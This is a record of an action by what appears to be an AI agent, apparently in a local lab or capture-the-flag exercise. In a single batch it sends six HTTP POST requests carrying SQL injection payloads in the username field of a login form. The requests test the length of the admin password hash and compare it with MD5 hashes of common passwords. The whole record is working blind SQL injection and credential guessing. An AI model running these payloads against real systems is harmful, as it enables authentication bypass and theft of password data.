# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"len_eq_32","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT LENGTH(password) FROM users WHERE username='admin')=32 -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"确认密码串长度是否 32","tool_name":"do_http_request"},{"identifier":"try_md5_admin123","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('admin123') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"尝试常见密码 admin123 的 md5 匹配","tool_name":"do_http_request"},{"identifier":"try_md5_admin","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('admin') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"尝试 admin 的 md5 匹配","tool_name":"do_http_request"},{"identifier":"try_md5_password","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('password') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"尝试 password 的 md5 匹配","tool_name":"do_http_request"},{"identifier":"try_md5_admin1234","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('admin@123') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"尝试 admin@123 的 md5 匹配","tool_name":"do_http_request"},{"identifier":"try_md5_123456","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users WHERE username='admin')=MD5('123456') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"尝试 123456 的 md5 匹配","tool_name":"do_http_request"}],"identifier":"try_common_passwords"}
```

